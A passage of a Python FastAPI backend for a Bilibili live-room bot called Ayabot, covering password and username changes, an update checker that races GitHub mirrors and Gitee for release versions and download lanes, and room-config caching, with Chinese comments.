        return JSONResponse({"error": "密码太短（至少 6 位）"}, status_code=400)

    users = _load_users()
    user_info = users.get(username)
    if not user_info:
        return JSONResponse({"error": "用户不存在"}, status_code=404)

    stored_hash = user_info.get("password_hash", "")
    if stored_hash and stored_hash != _hash_password(old_password):
        return JSONResponse({"error": "密码不对"}, status_code=403)

    # 允许修改用户名
    if new_username and new_username != username:
        if new_username in users:
            return JSONResponse({"error": "用户名已存在"}, status_code=400)
        # 迁移用户信息到新用户名
        users[new_username] = users.pop(username)
        users[new_username]["password_hash"] = _hash_password(new_password)
        users[new_username]["must_reset_password"] = False
        _save_users(users)
        # 更新当前session
        _SESSIONS[token] = (time.time() + _SESSION_TIMEOUT, new_username, role, body.get("allowed_rooms", []))
        # 旧用户名的其它会话必须失效（改密码/改名后旧凭证不能继续用）
        _drop_other_sessions(username)
        _drop_other_sessions(new_username, keep=token)
        return {"ok": True, "must_reset_password": False, "new_username": new_username}
    else:
        users[username]["password_hash"] = _hash_password(new_password)
        users[username]["must_reset_password"] = False
        _save_users(users)
        dropped = _drop_other_sessions(username, keep=token)
        return {"ok": True, "must_reset_password": False, "dropped_sessions": dropped}


# ══════════════════════════════════════════════════════════════
#  更新检查（自动选择国内可用的 GitHub 加速镜像）
# ══════════════════════════════════════════════════════════════

_UPDATE_REPO = "yujianke100/ayabot"
_UPDATE_ASSET = "Ayabot-latest.exe"
_GH_RELEASE_API = f"https://api.github.com/repos/{_UPDATE_REPO}/releases/latest"

# ── 线路候选 ──────────────────────────────────────────────
# 元数据（版本号）：国内优先、GitHub 直连垫底。
# 实测（2026-10）：gh-proxy.com 250ms 可用；hk.gh-proxy.com 1.2s 可用；
# gh-proxy.net / ghfast.top / ghproxy.net / gh.llkk.cc / ghfile.geekertao.top
# 对 api.github.com 返回 403 或 HTML 错误页，不能用于取版本号。
_META_SOURCES: tuple[tuple[str, str], ...] = (
    ("gh-proxy.com", "https://gh-proxy.com/"),
    ("hk.gh-proxy.com", "https://hk.gh-proxy.com/"),
    ("GitHub", ""),
)
# 安装包下载候选：国内线路在前，GitHub 直连垫底（仅作兜底展示）
# Gitee 走它自己的国内 CDN（foruda.gitee.com），实测约 2 MB/s，是最稳的一条。
_GITEE_REPO = "yujianke100/Ayabot"   # Gitee 上的仓库路径（owner/repo），需与密钥一致
_DOWNLOAD_SOURCES: tuple[tuple[str, str], ...] = (
    ("gh-proxy.com", "https://gh-proxy.com/"),
    ("hk.gh-proxy.com", "https://hk.gh-proxy.com/"),
    ("ghfast.top", "https://ghfast.top/"),
    ("ghproxy.net", "https://ghproxy.net/"),
    ("gh.llkk.cc", "https://gh.llkk.cc/"),
    ("ghfile.geekertao.top", "https://ghfile.geekertao.top/"),
    ("GitHub", ""),
)
# 取「最新版本号」的候选：用 releases/latest 的重定向，比 API 便宜也不吃限流。
# ghproxy.net 对 API 返回 403，但重定向路径可用，所以单独列一份。
_TAG_SOURCES: tuple[tuple[str, str], ...] = (
    ("gh-proxy.com", "https://gh-proxy.com/"),
    ("hk.gh-proxy.com", "https://hk.gh-proxy.com/"),
    ("ghproxy.net", "https://ghproxy.net/"),
    ("GitHub", ""),
)
# Gitee 的发行版 API（公开：无需 token，也不吃 GitHub 那 60 次/小时的限流）
# 注意：不能用 /releases/latest —— 那条会返回我们自己建的 `latest` 别名发行版
# （tag_name 字面就是 "latest"），拿不到真实版本号。改用列表接口再挑版本号最大的那个。
_GITEE_RELEASES_API = f"https://gitee.com/api/v5/repos/{_GITEE_REPO}/releases?per_page=20"
# 真实版本标签的形态（排除 latest 别名发行版）
_VERSION_TAG_RE = re.compile(r"^v?\d+(?:\.\d+)*$")

# ── 时间预算 ──────────────────────────────────────────────
# 国内直连 api.github.com / objects.githubusercontent.com 经常挂死到超时，
# 旧实现按顺序试（GitHub 先）会白等 8s，再等最慢的探测 10s，用户体感 10~18s。
# 现在：元数据并发抢答、探测到第一条可用线路后短暂宽限就收工。
_META_ATTEMPT_TIMEOUT = 5.0   # 单个元数据源超时
_META_BUDGET = 6.0            # 完整元数据抢答总预算
_META_STAGGER = 1.2           # GitHub 直连延迟起跑，给国内镜像让路
_TAG_BUDGET = 3.0             # 只取版本号的总预算（关键路径，短）
_META_EXTRA = 1.2             # 拿到版本号后，最多再花这么久等更新说明
_PROBE_TIMEOUT = 4.0          # 单条线路探测超时
_PROBE_BUDGET = 4.0           # 全部探测总预算
_PROBE_GRACE = 0.5            # 已有可用线路后，再收集候选的宽限时间
_UPDATE_CACHE_TTL = 600.0     # 成功结果缓存 10 分钟（静默检查直接复用）
#: **失败也要缓存，但要短**。以前只缓存成功结果，于是离线用户每次打开/刷新
#: 页面（前端会做一次 force=0 的静默检查）都要重跑全量测速 ——
#: 实测 9.6 秒、9 条线路全部超时，等于每次刷新都白打一轮外网。
#: 2 分钟：既让重复刷新不再重跑，又不会因为一次网络抖动把用户锁在
#: 「无法获取版本信息」上太久。
_UPDATE_FAIL_CACHE_TTL = 120.0

# 排序优先级：国内镜像优先于 GitHub 直连。
# 即使某次直连比镜像快几十毫秒也不要推荐直连 —— 国内直连时通时不通，
# 用户点下去很可能转圈或断掉；镜像慢一点但稳。
_LANE_PRIORITY = {"GitHub": 1}

# 最近一次检查结果（进程内缓存）。静默检查每次启动/刷新都调一次接口，
# 没有缓存就会反复测速，既慢又浪费。
_UPDATE_CACHE: dict[str, Any] = {"ts": 0.0, "payload": None}


async def _race_json(session: aiohttp.ClientSession, api_path: str) -> Optional[dict]:
    """并发向各元数据源取同一个 GitHub API JSON，先到先得。

    浏览器直连 api.github.com 在国内经常失败或超时，所以这类请求一律由服务端
    经国内镜像代取。
    """
    async def attempt(name: str, prefix: str, delay: float) -> Optional[dict]:
        if delay > 0:
            await asyncio.sleep(delay)
        try:
            async with session.get(
                prefix + api_path,
                timeout=aiohttp.ClientTimeout(total=_META_ATTEMPT_TIMEOUT),
            ) as resp:
                if resp.status != 200:
                    return None
                raw = await resp.read()
            data = json.loads(raw)
            return data if isinstance(data, dict) else None
        except Exception:  # noqa: BLE001
            return None

    tasks = [
        asyncio.create_task(attempt(n, p, _META_STAGGER if not p else 0.0))
        for n, p in _META_SOURCES
    ]
    try:
        for fut in asyncio.as_completed(tasks, timeout=_META_BUDGET):
            try:
                data = await fut
            except Exception:  # noqa: BLE001
                continue
            if data is not None:
                return data
        return None
    except asyncio.TimeoutError:
        return None
    finally:
        for t in tasks:
            t.cancel()


def _release_urls(latest: str) -> dict[str, str]:
    tag = f"v{latest}" if not latest.startswith("v") else latest
    return {
        "page": f"https://github.com/{_UPDATE_REPO}/releases/tag/{tag}",
        "asset": f"https://github.com/{_UPDATE_REPO}/releases/download/{tag}/{_UPDATE_ASSET}",
        # Gitee 上一版一发行版，附件名固定；这里拼的是「版本无关」的 latest 别名地址
        "gitee": f"https://gitee.com/{_GITEE_REPO}/releases/download/latest/{_UPDATE_ASSET}",
        "gitee_tag": f"https://gitee.com/{_GITEE_REPO}/releases/download/{tag}/{_UPDATE_ASSET}",
    }


def _download_lanes(asset_url: str, version: str | None = None) -> list[tuple[str, str]]:
    """按「国内优先、GitHub 直连最后」排好的 (线路名, 完整地址) 列表。

    Gitee 用 latest 别名（固定地址，不怕版本号变化）；下面还会追加一条按 tag 拼的，
    以防 latest 别名没建成功但版本发行版在。
    """
    tag = f"v{version}" if version and not str(version).startswith("v") else str(version or "")
    lanes: list[tuple[str, str]] = [
        ("gitee", f"https://gitee.com/{_GITEE_REPO}/releases/download/latest/{_UPDATE_ASSET}"),
    ]
    if tag:
        lanes.append(
            ("gitee (tag)", f"https://gitee.com/{_GITEE_REPO}/releases/download/{tag}/{_UPDATE_ASSET}")
        )
    lanes += [(name, prefix + asset_url) for name, prefix in _DOWNLOAD_SOURCES]
    return lanes


async def _fetch_release_meta(
    session: aiohttp.ClientSession, name: str, prefix: str
) -> tuple[Optional[dict], str]:
    """从直连/镜像取 latest release 元数据。返回 (数据, 线路名)。"""
    url = prefix + _GH_RELEASE_API
    try:
        async with session.get(
            url, timeout=aiohttp.ClientTimeout(total=_META_ATTEMPT_TIMEOUT)
        ) as resp:
            if resp.status != 200:
                logger.debug("update meta %s -> HTTP %s", name, resp.status)
                return None, name
            raw = await resp.read()
        try:
            data = json.loads(raw)
        except Exception:  # noqa: BLE001
            # 有的加速站出错时返回 200 + HTML 页面，不能当成功
            logger.debug("update meta %s -> 非 JSON 响应", name)
            return None, name
        if not isinstance(data, dict) or not data.get("tag_name"):
            return None, name
        return data, name
    except Exception as exc:  # noqa: BLE001
        logger.debug("update meta %s failed: %s", name, exc)
        return None, name


async def _fetch_latest_tag(
    session: aiohttp.ClientSession, name: str, prefix: str
) -> tuple[Optional[str], str]:
    """只用一次重定向拿到最新版本号，不碰 api.github.com。

    `github.com/<repo>/releases/latest` 会 302 到 `/releases/tag/vX`。
    这条路径的好处：① 不吃 API 的 60 次/小时限流；② api.github.com 被墙/限流时
    github.com 往往还能通；③ 只要一个请求，比拉整份 release JSON 快得多。
    """
    url = prefix + f"https://github.com/{_UPDATE_REPO}/releases/latest"
    try:
        async with session.get(
            url, allow_redirects=False,
            timeout=aiohttp.ClientTimeout(total=_META_ATTEMPT_TIMEOUT),
        ) as resp:
            loc = resp.headers.get("Location") or ""
            body = b""
            if not loc and resp.status == 200:
                body = await resp.read()
    except Exception as exc:  # noqa: BLE001
        logger.debug("latest tag %s failed: %s", name, exc)
        return None, name
    text = loc or body.decode("utf-8", "replace")
    match = re.search(r"/tag/(v?[\d][\w.\-]*)", text)
    if not match:
        return None, name
    return match.group(1), name


async def _fetch_gitee_tag(session: aiohttp.ClientSession) -> tuple[Optional[str], str]:
    """从 Gitee 的发行版 API 取最新版本号（公开、免 token、不吃 GitHub 限流）。

    走列表接口而不是 /releases/latest：后者会返回我们自己维护的 `latest` 别名
    （tag_name 字面是 "latest"），不是真实版本号。列表里同时有别名和真实版本，
    所以按「版本号最大」挑，不看创建时间（重发旧版本时创建时间会更新）。
    """
    try:
        async with session.get(
            _GITEE_RELEASES_API, timeout=aiohttp.ClientTimeout(total=_META_ATTEMPT_TIMEOUT)
        ) as resp:
            if resp.status != 200:
                return None, "gitee"
            raw = await resp.read()
        data = json.loads(raw)
        if not isinstance(data, list):
            return None, "gitee"
        best: Optional[str] = None
        best_key: tuple[int, ...] = ()
        for rel in data:
            tag = str((rel or {}).get("tag_name") or "").strip()
            if not _is_version_tag(tag):
                continue
            key = _version_tuple(tag)
            if key > best_key:
                best, best_key = tag, key
        return best, "gitee"
    except Exception as exc:  # noqa: BLE001
        logger.debug("gitee tag failed: %s", exc)
        return None, "gitee"


async def _fetch_tag_race(
    session: aiohttp.ClientSession,
) -> tuple[Optional[str], str, int]:
    """并发问「最新版本号」，只走 releases/latest 重定向（便宜、不吃 API 限流）。

    版本号是最关键的一步：拿到它才能拼出下载地址、开始测速。
    所以这一步用最轻的请求、只等第一条结果，不依赖 api.github.com。
    GitHub 直连延迟 _META_STAGGER 起跑，国内镜像先说话。
    """
    started = time.time()

    async def attempt(name: str, prefix: str, delay: float):
        if delay > 0:
            await asyncio.sleep(delay)
        return await _fetch_latest_tag(session, name, prefix)

    tasks = [
        asyncio.create_task(attempt(n, p, _META_STAGGER if not p else 0.0))
        for n, p in _TAG_SOURCES
    ]
    tasks.append(asyncio.create_task(_fetch_gitee_tag(session)))
    try:
        for fut in asyncio.as_completed(tasks, timeout=_TAG_BUDGET):
            try:
                tag, name = await fut
            except Exception:  # noqa: BLE001
                continue
            if tag:
                return tag, name, int((time.time() - started) * 1000)
        return None, "", int((time.time() - started) * 1000)
    except asyncio.TimeoutError:
        return None, "", int((time.time() - started) * 1000)
    finally:
        for t in tasks:
            t.cancel()


async def _probe_url(
    session: aiohttp.ClientSession,
    name: str,
    url: str,
    expected_size: int = 0,
) -> dict[str, Any]:
    """探测下载地址是否可用（Range 只取 1 字节，省流量）。

    传了 expected_size 时会核对镜像返回的文件总长：加速站普遍做缓存，
    Release 资产被重新上传后镜像仍可能吐旧文件（实测 gh.llkk.cc 就这样），
    这种线路标 stale，不能推荐给用户。
    """
    started = time.time()
    try:
        async with session.get(
            url, timeout=aiohttp.ClientTimeout(total=_PROBE_TIMEOUT),
            headers={"Range": "bytes=0-0"},
        ) as resp:
            ok = resp.status < 400
            size = resp.headers.get("Content-Range") or resp.headers.get("Content-Length") or ""
        total = 0
        if "/" in size:
            tail = size.rsplit("/", 1)[-1].strip()
            total = int(tail) if tail.isdigit() else 0
        elif size.strip().isdigit():
            total = int(size.strip())
        stale = bool(expected_size and total and total != expected_size)
        return {
            "name": name,
            "url": url,
            "ok": ok,
            "status": resp.status,
            "ms": int((time.time() - started) * 1000),
            "size": size,
            "total_bytes": total,
            "stale": stale,
        }
    except Exception as exc:  # noqa: BLE001
        return {
            "name": name,
            "url": url,
            "ok": False,
            "stale": False,
            "error": str(exc)[:80],
            "ms": int((time.time() - started) * 1000),
        }


async def _probe_one(
    session: aiohttp.ClientSession,
    name: str,
    url: str,
    expected_size: int,
    delay: float,
) -> dict[str, Any]:
    """延迟起跑的探测（GitHub 直连作为兜底，不给国内镜像抢跑）。"""
    if delay > 0:
        await asyncio.sleep(delay)
    return await _probe_url(session, name, url, expected_size)


async def _probe_all(
    session: aiohttp.ClientSession, lanes: list[tuple[str, str]], expected_size: int = 0
) -> list[dict[str, Any]]:
    """并发探测全部下载线路，拿到第一条可用线路后再等一小段就收工。

    不这样做的话，某条线路挂死（国内直连 GitHub 常见）会把整个请求拖到超时，
    哪怕国内镜像 0.6s 就已经答复了。
    """
    tasks = {
        asyncio.create_task(
            _probe_one(session, name, url, expected_size,
                       _PROBE_GRACE if name == "GitHub" else 0.0)
        ): (name, url)
        for name, url in lanes
    }
    results: list[dict[str, Any]] = []
    pending = set(tasks)
    grace_until: Optional[float] = None
    hard_deadline = time.time() + _PROBE_BUDGET

    def _has_good() -> bool:
        return any(r["ok"] and not r.get("stale") for r in results)

    while pending:
        now = time.time()
        wait = hard_deadline - now
        if grace_until is not None:
            wait = min(wait, grace_until - now)
        if wait <= 0:
            break
        done, pending = await asyncio.wait(pending, timeout=wait, return_when=asyncio.FIRST_COMPLETED)
        for t in done:
            try:
                results.append(t.result())
            except Exception as exc:  # noqa: BLE001
                name, url = tasks[t]
                results.append({"name": name, "url": url, "ok": False,
                                "stale": False, "error": str(exc)[:80], "ms": 0})
        if _has_good() and grace_until is None:
            grace_until = time.time() + _PROBE_GRACE

    had_good = _has_good()
    for t in pending:
        t.cancel()
        name, url = tasks[t]
        results.append({
            "name": name, "url": url, "ok": False, "stale": False,
            # 已有可用线路就收工 → 这条只是「没来得及测」，不是「不通」
            "skipped": had_good,
            "error": "未测速（已有更快的可用线路）" if had_good else "超时",
            "ms": int((time.time() - (hard_deadline - _PROBE_BUDGET)) * 1000),
        })
    return results


def _version_tuple(text: str) -> tuple[int, ...]:
    parts: list[int] = []
    for chunk in str(text).lstrip("vV").split("."):
        digits = "".join(ch for ch in chunk if ch.isdigit())
        parts.append(int(digits) if digits else 0)
    return tuple(parts)


def _is_version_tag(tag: str) -> bool:
    """`v1.2.3` / `1.2.3` 这类真实版本标签。

    Gitee 上还有我们自己维护的 `latest` 别名发行版，它不是版本号，必须排除，
    否则会拿 "latest" 当版本号去拼下载地址。
    """
    return bool(_VERSION_TAG_RE.match(str(tag or "").strip()))


@app.get("/api/update/check")
async def api_update_check(force: int = 0):
    """检查更新，并探测国内加速镜像可用性。

    很多国内用户直连 api.github.com / objects.githubusercontent.com 会超时，
    因此由服务端（就在用户机器上跑）并发向国内镜像要版本号、并发探测下载线路，
    把能用的地址按速度排好返回，前端不需要用户自己猜哪个镜像能用。

    结果缓存 10 分钟：静默检查（每次打开/刷新页面都会跑）直接吃缓存，
    只有用户手动点「检查更新」才带 force=1 强制重新测速。
    服务启动后还会在后台预热一次，所以第一次打开页面通常也是秒回。
    """
    started_at = time.time()
    if not force:
        cached = _UPDATE_CACHE.get("payload")
        cache_age = time.time() - float(_UPDATE_CACHE.get("ts") or 0.0)
        # 失败结果用短 TTL；成功结果用长 TTL
        ttl = _UPDATE_CACHE_TTL if _UPDATE_CACHE.get("ok") else _UPDATE_FAIL_CACHE_TTL
        if cached and cache_age < ttl:
            payload = dict(cached)
            payload["cached"] = True
            payload["cache_age"] = int(cache_age)
            payload["elapsed_ms"] = int((time.time() - started_at) * 1000)
            return payload

    payload = await _compute_update_payload()
    payload["cached"] = False
    payload["elapsed_ms"] = int((time.time() - started_at) * 1000)
    # 成功、失败都缓存（失败用短 TTL）。只缓存成功的话，
    # 离线用户每次刷新页面都会重跑一遍全量测速。
    _UPDATE_CACHE["ts"] = time.time()
    _UPDATE_CACHE["payload"] = payload
    _UPDATE_CACHE["ok"] = bool(payload.get("ok"))
    return payload


async def _warm_update_cache() -> None:
    """启动时后台预热更新检查结果（失败无所谓，用户点击时会再算一次）。"""
    try:
        await asyncio.sleep(5)
        if _UPDATE_CACHE.get("payload") and _UPDATE_CACHE.get("ok"):
            return
        payload = await _compute_update_payload()
        _UPDATE_CACHE["ts"] = time.time()
        _UPDATE_CACHE["payload"] = payload
        _UPDATE_CACHE["ok"] = bool(payload.get("ok"))
        if payload.get("ok"):
            logger.info(
                "update cache warmed: latest=%s via %s in %sms",
                payload.get("latest"), payload.get("meta_source"), payload.get("meta_ms"),
            )
    except Exception as exc:  # noqa: BLE001
        logger.debug("warm update cache failed: %s", exc)


async def _compute_update_payload() -> dict:
    started_at = time.time()
    current = get_version_display()

    meta: Optional[dict] = None
    meta_source = ""
    meta_ms = 0
    async with aiohttp.ClientSession(
        headers={"User-Agent": "Ayabot-UpdateChecker", "Accept": "application/vnd.github+json"},
        trust_env=True,
    ) as session:
        # 关键路径只有两步：① 问版本号 ② 测下载线路。
        # 更新说明（changelog）是附赠信息，不能拖慢这两步，所以它单独跑、
        # 只给很短的时间窗，拿不到就空着，用户点「查看更新日志」时再经镜像取。
        latest = ""
        tag, tag_source, tag_ms = await _fetch_tag_race(session)
        meta_task = asyncio.create_task(_race_json(session, _GH_RELEASE_API))
        if tag:
            latest = tag.lstrip("vV")
            meta_source, meta_ms = tag_source, tag_ms
            urls = _release_urls(latest)
            probe_task = asyncio.create_task(
                _probe_all(session, _download_lanes(urls["asset"], latest))
            )
            try:
                meta = await asyncio.wait_for(meta_task, timeout=_META_EXTRA)
            except Exception:  # noqa: BLE001  超时或失败都不影响主流程
                meta = None
                meta_task.cancel()
            probes = await probe_task
        else:
            # 版本号拿不到时退回完整元数据（还能从 assets 里读到版本）
            meta = await meta_task
            if meta is None:
                cur_ver = get_version().lstrip("v")
                urls = _release_urls(cur_ver)
                probes = await _probe_all(session, _download_lanes(urls["asset"], cur_ver))
                return {
                    "ok": False,
                    "error": "无法获取版本信息（直连与镜像均失败）",
                    "current": current,
                    "meta_ms": tag_ms,
                    "elapsed_ms": int((time.time() - started_at) * 1000),
                    "downloads": sorted(probes, key=lambda p: (not p["ok"], p.get("ms", 9999))),
                }
            latest = str(meta.get("tag_name") or "").lstrip("vV")
            meta_source, meta_ms = tag_source or "GitHub", tag_ms
            urls = _release_urls(latest)
            probes = await _probe_all(session, _download_lanes(urls["asset"], latest))

        # 从 release 元数据里取资产真实大小，用来识别镜像缓存的旧文件
        expected_size = 0
        digest = ""
        for asset in (meta.get("assets") or []) if meta else []:
            if isinstance(asset, dict) and asset.get("name") == _UPDATE_ASSET:
                expected_size = int(asset.get("size") or 0)
                digest = str(asset.get("digest") or "")
                break

    if expected_size:
        # 元数据里的真实大小是最权威的判据（probes 可能是在 meta 到达前跑的，重算一遍）
        for p in probes:
            p["stale"] = bool(
                p.get("ok") and p.get("total_bytes")
                and p["total_bytes"] != expected_size
            )
    else:
        # 只拿到版本号（没拿到完整元数据）时，用各线路一致的文件大小当参照，
        # 这样仍然能发现「某条镜像还吐着旧文件」。
        sizes = [p["total_bytes"] for p in probes if p.get("ok") and p.get("total_bytes")]
        if sizes:
            expected_size = max(set(sizes), key=sizes.count)
            for p in probes:
                p["stale"] = bool(
                    p.get("ok") and p.get("total_bytes")
                    and p["total_bytes"] != expected_size
                )

    # 优先级：可用 → 非旧缓存 → 国内镜像优先于 GitHub 直连 → 延迟
    downloads = sorted(
        probes,
        key=lambda p: (
            not p["ok"],
            bool(p.get("stale")),
            _LANE_PRIORITY.get(p["name"], 0),
            p.get("ms", 9999),
        ),
    )
    recommended = next((d for d in downloads if d["ok"] and not d.get("stale")), None)
    if recommended is None:
        # 全部线路都拿不到新文件时，至少给出可用的（并保留 stale 标记提醒用户）
        recommended = next((d for d in downloads if d["ok"]), None)
    if recommended is None and meta_source:
        # 探测全部超时，但版本号是从某条镜像拿到的 —— 该镜像的下载地址通常也能用
        if meta_source == "gitee":
            rec_url = urls.get("gitee") or urls["asset"]
        else:
            rec_url = dict(_META_SOURCES).get(meta_source, "") + urls["asset"]
        recommended = {
            "name": meta_source,
            "url": rec_url,
            "ok": True,
            "untested": True,
            "stale": False,
            "ms": 0,
        }
        downloads.insert(0, recommended)

    safe_meta = meta or {}
    payload = {
        "ok": True,
        "current": current,
        "latest": "v" + latest,
        "has_update": _version_tuple(latest) > _version_tuple(current),
        "meta_source": meta_source,
        "page_url": urls["page"],
        "changelog": str(safe_meta.get("body") or ""),
        "published_at": safe_meta.get("published_at") or "",
        "expected_bytes": expected_size,
        "asset_digest": digest,
        "downloads": downloads,
        "recommended": recommended,
        "meta_ms": meta_ms,
        "elapsed_ms": int((time.time() - started_at) * 1000),
        "cached": False,
    }
    return payload


@app.get("/api/update/changelog")
async def api_update_changelog(version: str = ""):
    """取某个版本的更新说明，由服务端经国内镜像代取。

    浏览器直连 api.github.com 在国内经常失败，前端原来直接 fetch 它会转圈或报错。
    """
    ver = version.strip().lstrip("vV")
    headers = {"User-Agent": "Ayabot-UpdateChecker", "Accept": "application/vnd.github+json"}
    async with aiohttp.ClientSession(headers=headers, trust_env=True) as session:
        data: Optional[dict] = None
        if ver:
            data = await _race_json(
                session, f"https://api.github.com/repos/{_UPDATE_REPO}/releases/tags/v{ver}"
            )
        if data is None:
            data = await _race_json(session, _GH_RELEASE_API)
    if not data:
        return {"ok": False, "version": ver, "body": "", "error": "无法获取更新说明"}
    return {
        "ok": True,
        "version": ver or str(data.get("tag_name") or "").lstrip("vV"),
        "name": data.get("name") or "",
        "body": str(data.get("body") or ""),
        "published_at": data.get("published_at") or "",
    }


# ══════════════════════════════════════════════════════════════
#  多房间管理 API
# ══════════════════════════════════════════════════════════════

_ROOMS_BASE_DIR: str = "."  # 由 init_app 设置

#: `_ROOMS_BASE_DIR` 的绝对路径解析缓存（键 = 原始字符串值）。
#: Windows 上 `Path.resolve()` 走 `nt._getfinalpathname`（每个路径分量一次系统调用），
#: 而它在这个文件里出现了 50+ 次、`/api/rooms` 每个房间都要走几遍 ——
#: 实测 6 个房间一次请求 26ms，其中 **16ms 是 resolve**。
#: 房间根目录一辈子不会变，但测试/多实例会改 `_ROOMS_BASE_DIR`，
#: 所以按「原始字符串」做键：值一变自然失效。
_ROOMS_BASE_RESOLVED: dict[str, Path] = {}


def _base() -> Path:
    """返回 `_ROOMS_BASE_DIR` 的绝对路径（带缓存）。**热路径一律用它。**"""
    raw = str(_ROOMS_BASE_DIR)
    hit = _ROOMS_BASE_RESOLVED.get(raw)
    if hit is not None:
        return hit
    resolved = Path(raw).resolve()
    if len(_ROOMS_BASE_RESOLVED) >= 8:
        _ROOMS_BASE_RESOLVED.clear()
    _ROOMS_BASE_RESOLVED[raw] = resolved
    return resolved


async def _resolve_room_id(anchor_uid: int) -> int:
    """通过 B站 API 从主播 UID 查询直播间号."""
    url = f"https://api.live.bilibili.com/room/v1/Room/getRoomInfoOld?mid={anchor_uid}"
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
        "Referer": "https://live.bilibili.com/",
    }
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as sess:
            async with sess.get(url, headers=headers) as resp:
                if resp.content_type != "application/json":
                    raise ValueError(f"B站 API 返回非 JSON (content_type={resp.content_type}), 可能被风控")
                data = await resp.json()
        if data.get("code") == 0:
            room_id = data.get("data", {}).get("room_id") or data.get("data", {}).get("roomid")
            if room_id:
                return int(room_id)
        raise ValueError(f"B站 API 返回异常: {data}")
    except Exception as exc:
        raise ValueError(f"无法解析直播间号 (UID={anchor_uid}): {exc}") from exc


#: 房间 config.yaml 的解析缓存：`{(绝对路径, mtime_ns, size): dict}`。
#: `/api/rooms` 每次请求都要列出全部房间并解析每一份 config.yaml —— 纯 Python
#: PyYAML 解析一份 3.5KB 配置要 2.0ms，30 个房间就是 60ms，而且**每次都重新解析**。
#: 配置文件的改动一定有 mtime/size 变化，按这两项缓存命中率接近 100%。
_ROOM_CFG_CACHE: dict[tuple[str, int, int], dict] = {}
_ROOM_CFG_CACHE_MAX = 200


def _room_cfg_cached(cfg_path: Path) -> tuple[dict, str]:
    """按 (路径, mtime_ns, size) 缓存房间配置的解析结果。

    返回 `(cfg, error)`。`error` 非空表示这份配置**读不出来**（YAML 语法错、
    根节点不是键值对、文件读不了）。以前这里默默 `cfg = {}`：
    房间列表里那张卡片就变成「名字空的、停着的普通房间」，用户完全看不出
    是这个房间的配置坏了 —— 他只会说「机器人又不工作了」。
    （`_room_cfg_cached` 自己不能抛：一个坏房间不该让整页列表 500。）
    """
    try:
        st = cfg_path.stat()
    except OSError as exc:
        return {}, f"读不到配置：{exc}"
    key = (str(cfg_path), st.st_mtime_ns, st.st_size)
    hit = _ROOM_CFG_CACHE.get(key)
    if hit is not None:
        return hit
    try:
        raw = yaml_load_text(cfg_path.read_text(encoding="utf-8"))
    except Exception as exc:  # noqa: BLE001 - 配置坏掉时不该让房间列表整页 500
        result = ({}, f"配置文件有语法错误：{exc}"[:300])
    else:
        if raw is None:
            result = ({}, "配置文件是空的")          # 空文件：load 得到 None
        elif not isinstance(raw, dict):
            result = ({}, f"配置文件顶层必须是键值对，当前是 {type(raw).__name__}")
        else:
            # 语法对了不代表能用（`anchor_uid: abc`、端口 70000、缺必填项…）。
            # 这里**顺手做一次完整校验**：结果跟着同一个 (mtime, size) 缓存，
            # 所以只在配置真的改过之后付一次代价，不是每个请求都付。
            # 不这么做的话，卡片上什么都看不出来 —— 用户只能点「启动」才知道
            # 是配置写错了，而他往往不会去点。
            try:
                load_config(str(cfg_path))
                result = (_cfg_dict(raw), "")
            except ConfigError as exc:
                result = (_cfg_dict(raw), str(exc)[:300])
            except Exception as exc:  # noqa: BLE001
                result = (_cfg_dict(raw), f"配置校验失败：{exc}"[:300])
    if len(_ROOM_CFG_CACHE) >= _ROOM_CFG_CACHE_MAX:
        # 只留最近的一批：房间被删/改过很多次时旧键会一直留着
        for k in list(_ROOM_CFG_CACHE)[: _ROOM_CFG_CACHE_MAX // 2]:
            _ROOM_CFG_CACHE.pop(k, None)
    _ROOM_CFG_CACHE[key] = result
    return result


def _list_rooms_from_disk() -> list[dict[str, Any]]:
    """扫描 rooms/ 目录列出所有房间."""
    from app.config import DEFAULT_ROOMS_DIR
    base = _base() / DEFAULT_ROOMS_DIR
    if not base.exists():
        return []
    rooms: list[dict[str, Any]] = []
    for d in sorted(base.iterdir()):
        if not d.is_dir():
            continue
        room_id = d.name
        cfg_path = d / "config.yaml"
        if not cfg_path.exists():
            continue
        # 读取关键信息（按 mtime+size 缓存，别每个请求都重新解析 YAML）
        cfg, cfg_err = _room_cfg_cached(cfg_path)
        rooms.append({
            "room_id": room_id,
            "anchor_uid": cfg.get("anchor_uid", 0),
            "room_display_id": cfg.get("room_display_id", 0),
            "bot_name": _cfg_dict(cfg.get("web_ui")).get("bot_name", ""),
            "status": room_status(room_id),
            "port": _cfg_dict(cfg.get("web_ui")).get("port", 8000),
            "account_uid": cfg.get("account_uid", ""),
            "account_nick": "",
            "room_name": cfg.get("room_name", ""),
            # 非空 = 这份配置读不出来，界面必须让用户看见（否则只是一张空卡片）
            "config_error": cfg_err,
        })
    return rooms


@app.get("/api/bilibili/user_info")
async def api_bilibili_user_info(mid: int):
    """代理 B站 API（获取用户昵称），避免前端跨域问题."""
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Referer": "https://www.bilibili.com/",
    }
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8), headers=headers) as s:
            async with s.get(f"https://api.bilibili.com/x/web-interface/card?mid={mid}") as r:
                if r.status == 200:
                    j = await r.json()
                    if j.get("code") == 0:
                        name = j.get("data", {}).get("card", {}).get("name", "")
                        return {"code": 0, "name": name}
                    return {"code": j.get("code"), "name": ""}
                return {"code": -1, "name": "", "error": "http error"}
    except Exception as exc:
        return {"code": -1, "name": "", "error": str(exc)}


def _rooms_list_blocking() -> list[dict[str, Any]]:
    """列出所有房间及状态（**同步**，必须放到线程里跑）。

    以前这一整段直接写在 `async def api_list_rooms` 里：解析每个房间的 config.yaml
    （纯 Python PyYAML 2ms/份）、`room_status()` 查进程、每个房间读两份状态 JSON。
    30 个房间实测把 uvicorn 的事件循环卡住 **351ms**，60 个房间 **551ms**。
    冻结 exe 里 WebUI 和所有 Bot 共用一条事件循环 —— 界面刷新一下，所有直播间的
    弹幕处理、心跳写入、消息发送全部停摆；心跳写不进去还会被守护进程判成假死重启。
    （和上一轮 `api_save_general_config` 195ms 是同一类问题。）
    """
    # 从 process_manager 查询状态
    rooms = _list_rooms_from_disk()
    # 补齐 account_nick
    accounts_map = {a["uid"]: a.get("nickname", "") for a in _list_accounts()}
    now = int(time.time())
    for r in rooms:
        if r.get("account_uid"):
